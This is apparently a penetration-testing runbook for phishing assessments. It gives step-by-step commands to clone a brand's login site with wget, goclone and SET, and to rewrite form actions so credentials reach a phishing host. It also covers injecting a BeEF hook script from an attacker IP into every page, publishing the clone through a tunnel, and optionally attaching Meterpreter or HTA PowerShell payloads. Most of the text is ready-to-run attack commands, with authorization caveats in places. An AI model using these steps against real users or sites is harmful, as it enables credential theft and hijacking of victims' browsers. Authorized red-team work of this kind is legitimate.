# Phishing Assessment: Cloning a Website

## When to use
Use a cloned mirror when the engagement requires a realistic login portal for credential capture, an out-of-band callback page, or a payload-delivery landing page that mirrors a trusted brand. Legality note: only clone assets belonging to (or explicitly authorized by) the client, and never send harvested credentials to a third party.

## Preconditions

| Requirement | Detail | Check |
|---|---|---|
| Authority | Written scope covering the domain, the phishing domain, and the test window | Scope ticket ID recorded |
| w3m/wget | GNU Wget ≥ 1.19 with `--adjust-extension` and `--convert-links` support | `wget --help \| grep -E 'adjust-extension\|convert-links'` |
| Static hosting | Python 3.6+ for `http.server` (any static server works) | `python3 -V` |
| Optional | `goclone` binary, or Go 1.20+ to build it | `goclone --help` |
| Optional | Social-Engineer Toolkit (`setoolkit`) installed and `cd /usr/share/setoolkit && ./setoolkit` | `setoolkit --help` |
| Optional | BeEF server on the attacker host for hook delivery | `beef-xss` reachable on its control port |
| Optional | Tunnel client (cloudflared/ngrok) for external delivery | `cloudflared --version` |

---

## Mirror with wget (primary method)

### When to use
Default choice for a full static mirror with rewritten local links. Works on any site reachable without JS rendering; fails on heavy-SPA or bot-protected targets.

### Actions

1. Mirror the target into a dedicated working directory, keeping the origin domain out of the path name used for delivery.
   ```bash
   mkdir -p ~/pentest/clones/target && cd ~/pentest/clones/target
   ```
2. Run the mirror pass. `--mirror` implies infinite recursion and `-N`; `--page-requisites` pulls CSS, JS, and images; `--convert-links` rewrites links to local files; `--adjust-extension` appends `.html` to non-static files so they are served as HTML.
   ```bash
   wget --mirror --page-requisites --convert-links --adjust-extension --no-check-certificate \
     --user-agent="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36" \
     --wait=0.5 --random-wait \
     https://target.example.com
   ```
3. Confirm the crawl did not die on a single response.
   ```bash
   find . -type f | wc -l
   grep -c "ERROR\|WARN" wget-log.txt 2>/dev/null
   ```
4. Strip absolute links that still point back at the live site (client-side rendered or escaped JSON strings).
   ```bash
   grep -rIl "https://target.example.com" . | tee files-with-live-links.txt
   sed -i 's#https://target\.example\.com#https://phish.example.com#g' $(cat files-with-live-links.txt)
   ```
5. Serve the mirror locally on the assessment host.
   ```bash
   cd ~/pentest/clones/target
   python3 -m http.server 8000
   ```
6. Verify the clone renders identically to the original (compare side by side) and that the login POST target was rewritten to your host.
   ```bash
   grep -rIn "action=\|method=\"post\"" --include=*.html . | head -40
   ```
7. Publish outward-facing only if required by the engagement (encrypted tunnel, no raw port exposure).
   ```bash
   cloudflared tunnel --url http://localhost:8000
   ```

### Notes
- `--adjust-extension` turns `index.php` into `index.php.html`; serve with a server that does not rewrite extensions.
- `--convert-links` only rewrites links discovered during the crawl; AJAX/XHR endpoints and absolute URLs in inline scripts survive as step 4 fixes.
- Never mirror with `wget -r` against a site without rate limiting: use `--wait`/`--random-wait` to avoid self-inflicted load and a blocked IP.

---

## Mirror with goclone

### When to use
Use when you want the site's directory structure and relative paths preserved without rewriting links, so the clone can be served from any host/subpath without modification.

### Actions

1. Install (or build) the tool.
   ```bash
   go install github.com/imthaghost/goclone@latest
   # or from source:
   git clone https://github.com/imthaghost/goclone && cd goclone && go build -o goclone
   ```
2. Clone the target into the current directory.
   ```bash
   goclone https://target.example.com
   ```
3. Inspect the produced tree.
   ```bash
   find . -maxdepth 3 -type d | head -40
   ```
4. Replace remaining absolute references with the phishing host.
   ```bash
   grep -rIl "target\.example\.com" . | xargs -r sed -i 's#target\.example\.com#phish.example.com#g'
   ```
5. Serve and validate.
   ```bash
   python3 -m http.server 8000
   ```

### Notes
- goclone is JS-agnostic like wget; it does not execute scripts.
- No `--convert-links` equivalent: relative asset paths only work if you serve from the directory tree root.

---

## Inject a BeEF hook into the clone

### When to use
Use to prove browser-side command execution on a consenting test participant's tab (payload delivery, fingerprinting, controlled popup). Requires explicit written authorization for the participant's browser and the client-approved callback domain.

### Actions

1. Start the BeEF server and read the hook URL it prints (default `http://<attacker-ip>:3000/hook.js`).
   ```bash
   beef-xss
   ```
2. Confirm the control panel is reachable from the participant network and note the WebSocket/hook port.
   ```bash
   ss -lntp | grep 3000
   ```
3. Insert the hook script into every HTML entry point of the clone, right before `</body>`.
   ```bash
   cd ~/pentest/clones/target
   grep -rl "</body>" --include=*.html . | while read -r f; do
     sed -i 's#</body>#<script src="http://ATTACKER_IP:3000/hook.js"></script></body>#g' "$f"
   done
   ```
4. For pages without `</body>` (or for a specific path), append the tag explicitly.
   ```bash
   printf '<script src="http://ATTACKER_IP:3000/hook.js"></script>\n' >> path/to/page.html
   ```
5. Place the hook on the phishing domain, and serve the clone over HTTPS so the browser does not block mixed content.
   ```bash
   cloudflared tunnel --url http://localhost:8000
   ```
6. Trigger the participant to open the cloned URL and watch for the victim browser in the BeEF panel.

### Notes
- Browsers block mixed-content scripts; the hook host must be HTTPS or the page must be HTTPS.
- Hook delivery is proof of execution, not persistence: the session dies when the tab closes.
- Keep the BeEF listener bound to the assessment interface, not `0.0.0.0` on a shared network.

---

## Capture credentials with the Social-Engineer Toolkit

### When to use
Use when the assessment needs an interactive credential-capture page with a cloned brand, redirect-after-submit logic, or a landing page that mirrors the target without hand-editing HTML.

### Actions

1. Launch the toolkit and choose the credential harvester module.
   ```bash
   cd /usr/share/setoolkit && ./setoolkit
   ```
2. In the menu: `Website Phishing` → `Credential Harvester` → `Clone a Website`.
3. Enter the target URL to clone and the phishing URL to deliver:
   ```
   Enter the URL of the website to clone: https://target.example.com
   Enter the URL of the phishing site: https://phish.example.com
   ```
4. Copy the generated `index.html` into the delivery host and serve it.
   ```bash
   python3 -m http.server 8000
   ```
5. If cloning is insufficient, use `Additional Payloads` → `Meterpreter` (or `HTA Powershell`) to attach a post-exploitation stage on submit, only where the scope permits code execution on the participant host.
6. Verify the harvester logs appear and that submitted data is stored locally and encrypted.
   ```bash
   ls -l ~/.config/setoolkit/ 2>/dev/null
   ```
7. Close the listener after the test window and delete stored harvests.

### Notes
- SET's clone step is a download-and-rewrite; it does not render JS, so SPAs clone poorly — use wget plus manual post-processing for those.
- Default harvester stores credentials in cleartext locally; restrict file permissions and purge immediately after the session.

---

## Post-mirror validation checklist

| Check | Command | Pass condition |
|---|---|---|
| Assets local | `grep -rI "src=\"http\|href=\"http" --include=*.html . \| head` | No live-site references remain |
| Form target rewritten | `grep -rIn "<form" --include=*.html .` | `action` points at phishing host |
| Broken links | `wget --spider --recursive --no-check-certificate http://localhost:8000 2>&1 \| grep -c "404"` | Zero 404s on internal links |
| JS endpoints rewritten | `grep -rIn "fetch(\|XMLHttpRequest\|/api/" --include=*.js . \| head` | Absolute API hosts replaced |
| Copyright/provenance | `grep -rIl "target\.example\.com" . \| wc -l` | Matches intended scope only |

## Cleanup

```bash
pkill -f "http.server 8000"
pkill -f beef-xss
rm -rf ~/pentest/clones/target
pkill -f cloudflared
```
